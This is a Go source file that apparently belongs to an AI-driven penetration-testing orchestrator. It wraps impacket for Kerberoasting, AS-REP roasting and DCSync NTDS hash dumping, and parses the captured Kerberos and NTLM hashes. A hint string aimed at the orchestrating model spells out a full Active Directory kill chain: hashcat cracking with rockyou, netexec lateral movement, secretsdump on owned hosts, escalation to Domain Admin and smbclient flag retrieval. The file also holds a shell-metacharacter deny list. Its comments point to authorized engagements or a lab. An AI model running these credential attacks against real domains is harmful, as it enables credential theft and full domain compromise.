package wrapper

import (
	"bytes"
	"context"
	"errors"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"regexp"
	"strings"
	"time"

	"gopkg.in/yaml.v3"
)

// ImpacketWrapper runs a tightly-scoped subset of impacket scripts
// against an engagement-scoped AD environment. T3 risk tier:
// credential-leveraging primitives (Kerberoasting, AS-REP Roasting,
// DCSync via secretsdump) that produce visible Kerberos/SMB log
// entries on the DC and may trigger EDR rules.
//
// v1 supports three actions:
//
//   - kerberoast         (GetUserSPNs.py -request)
//     Requests TGS tickets for accounts with SPNs;
//     captures Kerberoast hashes for offline crack.
//
//   - asreproast         (GetNPUsers.py -request -no-pass)
//     Requests AS-REP for accounts with Kerberos
//     pre-auth disabled; captures AS-REP hashes
//     for offline crack.
//
//   - secretsdump-ntds   (secretsdump.py -just-dc-ntlm)
//     DCSync against a domain controller to dump
//     NTLM hashes for every domain account.
//     Highest-impact, highest-burn action; the
//     engagement policy must explicitly authorize
//     post_exploitation T3 against the DC.
//
// What this wrapper does NOT do:
//
//   - NO psexec / smbexec / wmiexec / atexec (remote code execution
//     primitives need a separate wrapper + gate authority).
//   - NO ntlmrelayx (relay attacks need a separate wrapper).
//   - NO ticketer / goldenPac / golden / silver ticket forgery
//     (persistence-shaped actions need their own posture).
//   - NO smbclient interactive shell.
//
// SideEffects: target_traffic, logged_in_target_dc, kerberos_tickets_requested,
// and (for secretsdump-ntds) drsuapi_replication_triggered.
type ImpacketWrapper struct {
	// PythonPath is the absolute path to the python3 interpreter
	// used to run impacket scripts. If empty, resolved via
	// exec.LookPath("python3"). Tests inject a fake interpreter.
	PythonPath string

	// ScriptDir is the directory holding the impacket scripts
	// (GetUserSPNs.py, GetNPUsers.py, secretsdump.py). If empty,
	// the wrapper tries to find each script via exec.LookPath
	// (impacket-installed scripts ship symlinks like
	// `impacket-GetUserSPNs`).
	ScriptDir string
}

// Name returns the wrapper identifier.
func (ImpacketWrapper) Name() string { return "impacket" }

// Description returns a short summary.
func (ImpacketWrapper) Description() string {
	return "impacket subset wrapper -- kerberoast / asreproast / secretsdump-ntds (T3 post-credential AD primitives)"
}

// RiskTier declares this as credentialed exploitation.
func (ImpacketWrapper) RiskTier() string { return "T3" }

// Category declares this as post_exploitation. Each action requires
// a valid credential and produces visible Kerberos / DRSUAPI logs.
func (ImpacketWrapper) Category() string { return "post_exploitation" }

// BurnClass is high. Kerberoast / AS-REP Roast hit Kerberos event
// 4769 / 4768 on the DC; secretsdump-ntds triggers DRSUAPI replication
// (event 4662 + DRS-side notifications) which is the canonical
// "DCSync detected" signal.
func (ImpacketWrapper) BurnClass() string { return "high" }

// SideEffectsDeclared returns the side-effect categories.
func (ImpacketWrapper) SideEffectsDeclared() []string {
	return []string{
		"target_traffic",
		"logged_in_target_dc",
		"kerberos_tickets_requested",
	}
}

// impacketActions enumerates allowed actions and the script each maps to.
var impacketActions = map[string]string{
	"kerberoast":       "GetUserSPNs.py",
	"asreproast":       "GetNPUsers.py",
	"secretsdump-ntds": "secretsdump.py",
}

// impacketScriptAliases are the impacket-* PATH aliases shipped by
// the impacket pip install (or apt package); the wrapper tries these
// in order when ScriptDir is empty.
var impacketScriptAliases = map[string][]string{
	"GetUserSPNs.py": {"impacket-GetUserSPNs", "GetUserSPNs.py"},
	"GetNPUsers.py":  {"impacket-GetNPUsers", "GetNPUsers.py"},
	"secretsdump.py": {"impacket-secretsdump", "secretsdump.py"},
}

// Pattern restrictions on credential fields (defense in depth even
// though argv goes via exec.Command, never via /bin/sh).
var impacketDomainPattern = regexp.MustCompile(`^[A-Za-z0-9._\-]+$`)
var impacketUsernamePattern = regexp.MustCompile(`^[A-Za-z0-9._\-@$]+$`)
var impacketHostPattern = regexp.MustCompile(`^[A-Za-z0-9._\-]+$`)
var impacketHashPattern = regexp.MustCompile(`^[a-fA-F0-9]{32}(:[a-fA-F0-9]{32})?$`)
var impacketCredMetacharRejects = []string{"`", "$(", "${", "&&", "||", ">", "<", "\n", "\r", ";"}

// Validate inspects Invocation params.
func (w ImpacketWrapper) Validate(inv Invocation) error {
	if inv.Target == "" {
		return errors.New("impacket: target required (use the DC or auth-target host)")
	}
	if !impacketHostPattern.MatchString(inv.Target) {
		return fmt.Errorf("impacket: target %q contains rejected characters", inv.Target)
	}

	actionV, ok := inv.Params["action"]
	if !ok {
		return errors.New("impacket: params.action required (kerberoast|asreproast|secretsdump-ntds)")
	}
	action, err := stringParam(actionV)
	if err != nil {
		return fmt.Errorf("impacket: action: %w", err)
	}
	if _, ok := impacketActions[action]; !ok {
		return fmt.Errorf("impacket: action %q not in {kerberoast, asreproast, secretsdump-ntds}", action)
	}

	domainV, ok := inv.Params["domain"]
	if !ok {
		return errors.New("impacket: params.domain required (NetBIOS or FQDN)")
	}
	domain, err := stringParam(domainV)
	if err != nil {
		return fmt.Errorf("impacket: domain: %w", err)
	}
	if !impacketDomainPattern.MatchString(domain) {
		return fmt.Errorf("impacket: domain %q contains rejected characters", domain)
	}

	usernameV, ok := inv.Params["username"]
	if !ok {
		return errors.New("impacket: params.username required")
	}
	username, err := stringParam(usernameV)
	if err != nil {
		return fmt.Errorf("impacket: username: %w", err)
	}
	if !impacketUsernamePattern.MatchString(username) {
		return fmt.Errorf("impacket: username %q contains rejected characters", username)
	}

	hasPwd := false
	hasHash := false
	hasNoPass := false
	if v, ok := inv.Params["password"]; ok {
		s, err := stringParam(v)
		if err != nil {
			return fmt.Errorf("impacket: password: %w", err)
		}
		if s != "" {
			for _, bad := range impacketCredMetacharRejects {
				if strings.Contains(s, bad) {
					return fmt.Errorf("impacket: password contains rejected sequence %q", bad)
				}
			}
			hasPwd = true
		}
	}
	if v, ok := inv.Params["ntlm_hash"]; ok {
		s, err := stringParam(v)
		if err != nil {
			return fmt.Errorf("impacket: ntlm_hash: %w", err)
		}
		if s != "" {
			if !impacketHashPattern.MatchString(s) {
				return fmt.Errorf("impacket: ntlm_hash %q malformed (expect 32 hex or LM:NT)", s)
			}
			hasHash = true
		}
	}
	if v, ok := inv.Params["no_pass"]; ok {
		if b, _ := v.(bool); b {
			hasNoPass = true
		}
	}

	// asreproast can run without auth (-no-pass) to enumerate
	// pre-auth-disabled accounts. Other actions require some form
	// of credential.
	if action != "asreproast" && !hasPwd && !hasHash {
		return errors.New("impacket: action requires params.password or params.ntlm_hash")
	}
	if action == "asreproast" && !hasPwd && !hasHash && !hasNoPass {
		return errors.New("impacket: asreproast needs password, ntlm_hash, or no_pass=true")
	}

	if v, ok := inv.Params["dc_ip"]; ok {
		s, err := stringParam(v)
		if err != nil {
			return fmt.Errorf("impacket: dc_ip: %w", err)
		}
		if s != "" && !impacketHostPattern.MatchString(s) {
			return fmt.Errorf("impacket: dc_ip %q contains rejected characters", s)
		}
	}
	if v, ok := inv.Params["timeout_sec"]; ok {
		if _, err := paramToInt(v); err != nil {
			return fmt.Errorf("impacket: timeout_sec: %w", err)
		}
	}
	return nil
}

// impacketIntelPatterns extract structured signal from impacket
// stdout. Each unique match becomes a discrete Finding.
var impacketIntelPatterns = []struct {
	kind  string
	title string
	re    *regexp.Regexp
}{
	{
		kind:  "kerberoast_hash",
		title: "Impacket captured Kerberos TGS hash (kerberoast)",
		re:    regexp.MustCompile(`\$krb5tgs\$23\$\S+`),
	},
	{
		kind:  "asreproast_hash",
		title: "Impacket captured Kerberos AS-REP hash (asreproast)",
		re:    regexp.MustCompile(`\$krb5asrep\$23\$\S+`),
	},
	{
		kind:  "ntlm_hash_dumped",
		title: "Impacket dumped NTLM hash from NTDS",
		// secretsdump output line: `Domain\user:RID:LMhash:NThash:::`
		re: regexp.MustCompile(`(?m)^(?:[A-Za-z0-9._\-]+\\)?([A-Za-z0-9._$\-]+):\d+:[a-fA-F0-9]{32}:[a-fA-F0-9]{32}:::`),
	},
	{
		kind:  "kerberos_account_with_spn",
		title: "Impacket discovered AD account with SPN",
		// GetUserSPNs output line shape includes ServicePrincipalName.
		re: regexp.MustCompile(`(?m)^\S+/\S+\s+(\S+)\s+`),
	},
	{
		kind:  "kerberos_no_preauth_user",
		title: "Impacket discovered AD account with Kerberos pre-auth disabled",
		// GetNPUsers output: `[*] Getting AS-REP for user 'alice'`
		re: regexp.MustCompile(`Getting AS-REP for user '([^']+)'`),
	},
}

// Execute runs the selected impacket script.
func (w ImpacketWrapper) Execute(ctx context.Context, inv Invocation) (*Output, error) {
	if err := w.Validate(inv); err != nil {
		return nil, err
	}

	action := inv.Params["action"].(string)
	script := impacketActions[action]
	scriptPath, err := w.resolveScript(script)
	if err != nil {
		return nil, err
	}

	args := w.buildArgs(action, script, inv)

	timeout := inv.Timeout
	if timeout <= 0 {
		if v, ok := inv.Params["timeout_sec"]; ok {
			if n, err := paramToInt(v); err == nil && n > 0 {
				timeout = time.Duration(n) * time.Second
			}
		}
	}
	if timeout <= 0 {
		timeout = 180 * time.Second
	}
	cctx, cancel := context.WithTimeout(ctx, timeout)
	defer cancel()

	startedAt := time.Now().UTC()

	var cmd *exec.Cmd
	if strings.HasSuffix(scriptPath, ".py") {
		py := w.PythonPath
		if py == "" {
			p, err := exec.LookPath("python3")
			if err != nil {
				return nil, fmt.Errorf("impacket: python3 not on PATH: %w", err)
			}
			py = p
		}
		full := append([]string{scriptPath}, args...)
		cmd = exec.CommandContext(cctx, py, full...)
	} else {
		// impacket-NAME alias binary; call directly.
		cmd = exec.CommandContext(cctx, scriptPath, args...)
	}
	cmd.Env = append(os.Environ(),
		"AUSPEX_ENGAGEMENT_ID="+inv.EngagementID,
		"AUSPEX_INVOCATION_ID="+inv.InvocationID,
	)
	var stdout, stderr bytes.Buffer
	cmd.Stdout = &stdout
	cmd.Stderr = &stderr

	runErr := cmd.Run()
	completedAt := time.Now().UTC()

	exitCode := 0
	if runErr != nil {
		if exitErr, ok := runErr.(*exec.ExitError); ok {
			exitCode = exitErr.ExitCode()
		} else if cctx.Err() == context.DeadlineExceeded {
			exitCode = 124
		} else {
			return nil, fmt.Errorf("impacket: %w", runErr)
		}
	}

	stdoutBytes, stdoutTrunc := truncateBytes(stdout.Bytes(), MaxOutputBytes)
	stderrBytes, stderrTrunc := truncateBytes(stderr.Bytes(), MaxOutputBytes)

	out := &Output{
		ExitCode:    exitCode,
		Duration:    completedAt.Sub(startedAt),
		StartedAt:   startedAt,
		CompletedAt: completedAt,
		Stderr:      string(stderrBytes),
		SideEffects: w.SideEffectsDeclared(),
	}

	primary := Finding{
		Kind:          "impacket_run",
		Asset:         inv.Target,
		Severity:      "info",
		Title:         "impacket " + action + " against " + inv.Target,
		EvidenceClass: EvidenceObserved,
		Detail: map[string]any{
			"action":           action,
			"script":           script,
			"target":           inv.Target,
			"args":             args,
			"exit_code":        exitCode,
			"duration_ms":      out.Duration.Milliseconds(),
			"stdout_preview":   firstChars(stdoutBytes, 4000),
			"stdout_bytes":     len(stdout.Bytes()),
			"stdout_truncated": stdoutTrunc,
			"stderr_bytes":     len(stderr.Bytes()),
			"stderr_truncated": stderrTrunc,
		},
	}
	out.Findings = []Finding{primary}

	if inv.EvidenceDir != "" {
		if err := os.MkdirAll(inv.EvidenceDir, 0o700); err == nil {
			_ = os.WriteFile(filepath.Join(inv.EvidenceDir, "stdout.log"), stdoutBytes, 0o600)
			if len(stderrBytes) > 0 {
				_ = os.WriteFile(filepath.Join(inv.EvidenceDir, "stderr.log"), stderrBytes, 0o600)
			}
		}
	}

	stdoutStr := string(stdoutBytes)
	seen := map[string]bool{}
	for _, p := range impacketIntelPatterns {
		for _, m := range p.re.FindAllStringSubmatch(stdoutStr, -1) {
			value := m[0]
			if len(m) > 1 && m[1] != "" {
				value = m[1]
			}
			key := p.kind + ":" + value
			if seen[key] {
				continue
			}
			seen[key] = true
			sev := "info"
			switch p.kind {
			case "kerberoast_hash", "asreproast_hash", "ntlm_hash_dumped":
				sev = "high"
			case "kerberos_account_with_spn", "kerberos_no_preauth_user":
				sev = "medium"
			}
			detail := map[string]any{
				"action":  action,
				"script":  script,
				"target":  inv.Target,
				"value":   value,
				"pattern": p.re.String(),
			}
			// v0.4.23 per-kind enrichment: surface the captured
			// hash / username explicitly so the orchestrator's
			// state-passing block (renderPriorStateForExecutor)
			// has concrete values to thread into the next
			// subtask's goal text. Without this the strategist
			// sees "kerberoast_hash captured" but no actual hash,
			// and reverts to guessing.
			switch p.kind {
			case "kerberoast_hash", "asreproast_hash":
				detail["hash"] = m[0]
				if u := extractHashUser(m[0]); u != "" {
					detail["username"] = u
				}
				// Kill-chain SEQUENCING hint. The model reliably
				// REACHES for end-game moves (secretsdump / DCSync)
				// straight off a low-priv foothold, skipping the
				// crack+escalate middle. DCSync needs Domain Admin /
				// replication rights the foothold does NOT have, so
				// it fails and the run stalls. Spell out the order so
				// the Strategist sees it in PriorFindings:
				detail["next_steps"] = "NEXT, IN ORDER (do NOT jump to secretsdump/DCSync — you are not Domain Admin yet): " +
					"(1) CRACK this hash offline: `shell_exec hashcat -m 13100 <hash-file> /usr/share/wordlists/rockyou.txt` " +
					"(asreproast uses -m 18200). " +
					"(2) The cracked password belongs to the SERVICE ACCOUNT. An MSSQLSvc SPN means that account is typically LOCAL ADMIN on the SQL host named in the SPN (e.g. MSSQLSvc/castelblack...). " +
					"(3) Authenticate to THAT host with the cracked cred (`netexec smb <spn-host> -u <svc> -p <cracked>`); a `(Pwn3d!)` there means local admin. " +
					"(4) Run `secretsdump` against the host you now own to harvest more creds / the local SAM, then pivot toward Domain Admin. " +
					"(5) ONLY run secretsdump/DCSync against the DC once you hold Domain Admin or replication rights. " +
					"(6) Once you have admin on the DC, read the flag: `smbclient //<dc>/C$ -U '<user>%<pass>' -c 'get flag.txt -'`."
			case "ntlm_hash_dumped":
				// Pattern captures m[1]=username; full line
				// m[0] is `Domain\user:RID:LM:NT:::`. Split for
				// the NT hash specifically.
				detail["username"] = value
				if parts := strings.Split(m[0], ":"); len(parts) >= 4 {
					detail["lm_hash"] = parts[2]
					detail["ntlm_hash"] = parts[3]
				}
			case "kerberos_no_preauth_user":
				detail["username"] = value
				detail["hint"] = "asreproast candidate: dispatch impacket asreproast against this username"
			case "kerberos_account_with_spn":
				detail["username"] = value
				detail["hint"] = "kerberoast candidate: dispatch impacket kerberoast against this SPN"
			}
			out.Findings = append(out.Findings, Finding{
				Kind:          p.kind,
				Asset:         value,
				Severity:      sev,
				Title:         p.title + ": " + value,
				Description:   "impacket auto-extracted from " + script + " stdout",
				EvidenceClass: EvidenceObserved,
				Detail:        detail,
			})
		}
	}

	if inv.EvidenceDir != "" && len(out.Findings) > 0 {
		if y, mErr := yaml.Marshal(out.Findings); mErr == nil {
			_ = os.WriteFile(filepath.Join(inv.EvidenceDir, "findings.yaml"), y, 0o600)
		}
	}

	return out, nil
}

// resolveScript locates an impacket script, checking ScriptDir first
// then PATH for the script (or impacket-* alias).
func (w ImpacketWrapper) resolveScript(script string) (string, error) {
	if w.ScriptDir != "" {
		p := filepath.Join(w.ScriptDir, script)
		if _, err := os.Stat(p); err == nil {
			return p, nil
		}
	}
	for _, name := range impacketScriptAliases[script] {
		if p, err := exec.LookPath(name); err == nil {
			return p, nil
		}
	}
	return "", fmt.Errorf("impacket: script %q not found (tried ScriptDir + PATH aliases %v)",
		script, impacketScriptAliases[script])
}

// buildArgs constructs argv for the selected action.
func (w ImpacketWrapper) buildArgs(action, script string, inv Invocation) []string {
	domain := stringOr(inv.Params, "domain", "")
	username := stringOr(inv.Params, "username", "")
	password := stringOr(inv.Params, "password", "")
	hash := stringOr(inv.Params, "ntlm_hash", "")
	dcIP := stringOr(inv.Params, "dc_ip", "")
	noPass := boolOr(inv.Params, "no_pass", false)

	credURI := domain + "/" + username
	if password != "" {
		credURI += ":" + password
	}
	// For secretsdump, target is appended to the cred URI with @host.
	if action == "secretsdump-ntds" {
		credURI += "@" + inv.Target
	}

	args := []string{}
	if action == "secretsdump-ntds" {
		args = append(args, "-just-dc-ntlm")
	} else {
		args = append(args, "-request")
	}
	if hash != "" {
		args = append(args, "-hashes", "00000000000000000000000000000000:"+hash[len(hash)-32:])
	}
	if noPass {
		args = append(args, "-no-pass")
	}
	if dcIP != "" && action != "secretsdump-ntds" {
		args = append(args, "-dc-ip", dcIP)
	}
	if action == "asreproast" || action == "kerberoast" {
		args = append(args, "-format", "hashcat")
	}
	args = append(args, credURI)
	return args
}

// stringOr returns the string param value or a default.
func stringOr(params map[string]any, key, fallback string) string {
	v, ok := params[key]
	if !ok {
		return fallback
	}
	s, ok := v.(string)
	if !ok {
		return fallback
	}
	return s
}

// boolOr returns the bool param value or a default.
func boolOr(params map[string]any, key string, fallback bool) bool {
	v, ok := params[key]
	if !ok {
		return fallback
	}
	b, ok := v.(bool)
	if !ok {
		return fallback
	}
	return b
}
